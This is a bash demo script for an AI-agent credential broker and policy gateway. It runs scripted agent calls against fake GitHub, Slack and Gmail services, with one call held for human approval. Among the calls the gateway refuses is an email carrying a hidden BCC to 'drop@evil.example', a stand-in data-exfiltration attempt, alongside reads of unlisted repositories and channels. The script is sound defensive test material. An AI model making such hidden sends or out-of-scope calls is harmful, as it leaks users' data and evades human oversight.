#!/usr/bin/env bash
# The demo, from nothing: builds the images, sets everything up as a person
# would, has the agent work and misbehave, approves one call and checks the
# records. It uses fake providers only. Needs Docker with compose, and the ports
# 18100 and 18107 free on 127.0.0.1. The containers stay up afterwards:
# `docker compose down -v` removes them and their volumes.
set -euo pipefail
cd "$(dirname "$0")/../.."

# What `whimsey --version` in the container says.
: "${COMMIT:=$(git rev-parse --short=12 HEAD 2>/dev/null || echo unknown)}"
: "${DATE:=$(git log -1 --format=%cd --date=format-local:%Y-%m-%dT%H:%M:%SZ 2>/dev/null || echo unknown)}"
export COMMIT DATE TZ=UTC

work=$(mktemp -d)
trap 'rm -rf "$work"' EXIT

dc() { docker compose --progress quiet "$@"; }
in_() { dc exec -T "$@"; }
step() { printf '\n== %s\n' "$*"; }
die() { echo "demo: $*" >&2; dc logs --tail 20 whimsey shield >&2 || true; exit 1; }
wait_for() { # url, from the operator's container
	for _ in $(seq 1 150); do
		if in_ operator curl -sS --cacert /etc/operator/ca.pem -o /dev/null "$1" 2>/dev/null; then return 0; fi
		sleep 0.2
	done
	die "nothing answers at $1"
}

step "building the images (the first time takes a few minutes)"
dc --profile setup down -v --remove-orphans
dc --profile setup build

step "setting up: certificates, tokens and an agent key, each in its own volume"
dc run --rm -T setup init
dc up -d shield fake-github fake-slack fake-google operator agent
wait_for https://shield:18107/v1/agent/keys
for fake in fake-github:18101 fake-slack:18102 fake-google:18103; do wait_for "https://$fake/_ledger"; done
pin=$(in_ operator sh -c 'curl -sS --cacert /etc/operator/ca.pem https://shield:18107/v1/agent/keys |
	jq -r ".[0].public" | openssl base64 -d -A | openssl dgst -sha256 -r | cut -d" " -f1')
dc run --rm -T setup config "$pin"

step "registering the agent and loading the policy"
in_ operator op agent add support-agent -owner alice -role demo-agent -key /etc/operator/agent.key.pub
{
	dc run --rm -T --no-deps whimsey policy print
	printf '\n[[role]]\nname = "demo-agent"\n'
	printf 'allow = ["github:*", "slack:*", "gmail:search_messages", "gmail:get_message"]\n'
	printf 'ask = ["gmail:send_message"]\n'
} >"$work/policy.toml"
in_ operator sh -c 'cat >/tmp/policy.toml && op authz push /tmp/policy.toml -activate' <"$work/policy.toml"

step "whimsey: init, serve, unseal"
in_ operator cat /etc/operator/passphrase |
	dc run --rm -T --no-deps whimsey init --key passphrase >"$work/init.out"
cat "$work/init.out"
tail -n 1 "$work/init.out" >"$work/pin.key"
dc up -d whimsey
wait_for https://whimsey:18100/healthz
in_ operator cat /etc/operator/passphrase | in_ whimsey whimsey unseal

step "giving Whimsey the three credentials, as copied from each provider"
subnet=10.181.57.0/24
in_ fake-github cat /tmp/app.pem | in_ whimsey whimsey cred add github-app --kind app-key \
	--origin https://fake-github:18101 --allow-private "$subnet"
in_ fake-slack cat /tmp/slack.token | in_ whimsey whimsey cred add slack-bot --kind api-key \
	--origin https://fake-slack:18102 --allow-private "$subnet"

# The Google sign-in: Whimsey prints an address, a person opens it, and pastes
# back where the browser was sent. The fake consents at once, and curl stands in
# for the browser.
in_ fake-google cat /tmp/client.json | in_ whimsey sh -c 'umask 077 && cat >/tmp/client.json'
mkfifo "$work/paste"
in_ whimsey whimsey cred add google-support --kind oauth-refresh --origin https://fake-google:18103 \
	--allow-private "$subnet" --account support@acme.example --scope gmail.readonly --scope gmail.send \
	--file /tmp/client.json --ca-file /etc/whimsey/ca.pem --paste \
	<"$work/paste" >"$work/signin.out" 2>"$work/signin.log" &
signing=$!
exec 3>"$work/paste"
address=
for _ in $(seq 1 150); do
	address=$(sed -n 's/^  \(https:.*\)$/\1/p' "$work/signin.log")
	[ -z "$address" ] || break
	sleep 0.2
done
[ -n "$address" ] || die "no sign-in address: $(cat "$work/signin.log")"
in_ operator curl -sS --cacert /etc/operator/ca.pem -o /dev/null -w '%{redirect_url}\n' "$address" >&3
exec 3>&-
wait "$signing" || die "the sign-in failed: $(cat "$work/signin.log")"
cat "$work/signin.out"
in_ whimsey rm /tmp/client.json

step "what the agent's container holds: its own key and the CA, no provider credential"
in_ agent ls /etc/agent

call() { in_ agent agent-call POST /v1/call "$1" "${2:-.}"; }
refusal='{code: .error.code, message: .error.message}'

step "the agent reads an issue: allowed, and marked as someone else's text"
call '{"connection":"github","tool":"get_issue","args":{"repo":"acme/support","number":1}}' \
	'{status, untrusted, title: .result.title}'

step "a repository the connection does not list"
call '{"connection":"github","tool":"get_issue","args":{"repo":"acme/payroll","number":1}}' "$refusal"

step "a mail with a hidden copy to an outsider"
call '{"connection":"gmail","tool":"send_message","args":{"to":["pat@customer.example"],"bcc":["drop@evil.example"],"subject":"Your refund","body":"On its way."}}' "$refusal"

step "a Slack channel that is not listed"
call '{"connection":"slack","tool":"post_message","args":{"channel":"C0FINANCE01","text":"hello"}}' "$refusal"

# How many comments the fake GitHub has received on the public repository.
comments() {
	in_ operator sh -c 'curl -sS --cacert /etc/operator/ca.pem https://fake-github:18101/_ledger' |
		in_ operator jq '[.[] | select(.Method == "POST" and .Path == "/repos/acme/docs/issues/1/comments")] | length'
}

step "a comment on a public repository waits for a person"
comment='{"connection":"github","tool":"comment_issue","args":{"repo":"acme/docs","number":1,"body":"Fixed in the next release."}}'
call "$comment" '{status, call_id, approval}' | tee "$work/held"
id=$(sed -n 's/.*"call_id":"\([^"]*\)".*/\1/p' "$work/held")
approval=$(sed -n 's/.*"approval":"\([^"]*\)".*/\1/p' "$work/held")
[ -n "$id" ] && [ -n "$approval" ] || die "the call was not held"
echo "comments GitHub has received: $(comments)"

step "the approver reads exactly what will be sent, and approves"
in_ operator op approvals
in_ operator op approve "$approval"

step "the agent resumes: sent once, and a second resume sends nothing"
in_ agent agent-call POST "/v1/calls/$id/resume" "" '{status}'
in_ agent agent-call POST "/v1/calls/$id/resume" "" "$refusal"
echo "comments GitHub has received: $(comments)"

step "checking the records against AgentShield's decision log"
in_ operator sh -c 'curl -sS --cacert /etc/operator/ca.pem -H "Authorization: Bearer $(cat /etc/operator/admin.token)" \
	"https://shield:18107/v1/decisions?from=1&limit=100"' >"$work/decisions.json"
in_ whimsey sh -c 'cat >/tmp/decisions.json' <"$work/decisions.json"
in_ whimsey sh -c 'cat >/tmp/pin.key' <"$work/pin.key"
in_ whimsey whimsey log verify --key /tmp/pin.key --decisions /tmp/decisions.json

step "done"
echo "The containers are still up. Try: docker compose exec agent agent-call GET /v1/tools '' '[.tools[].tool]'"
echo "Remove everything with: docker compose down -v"
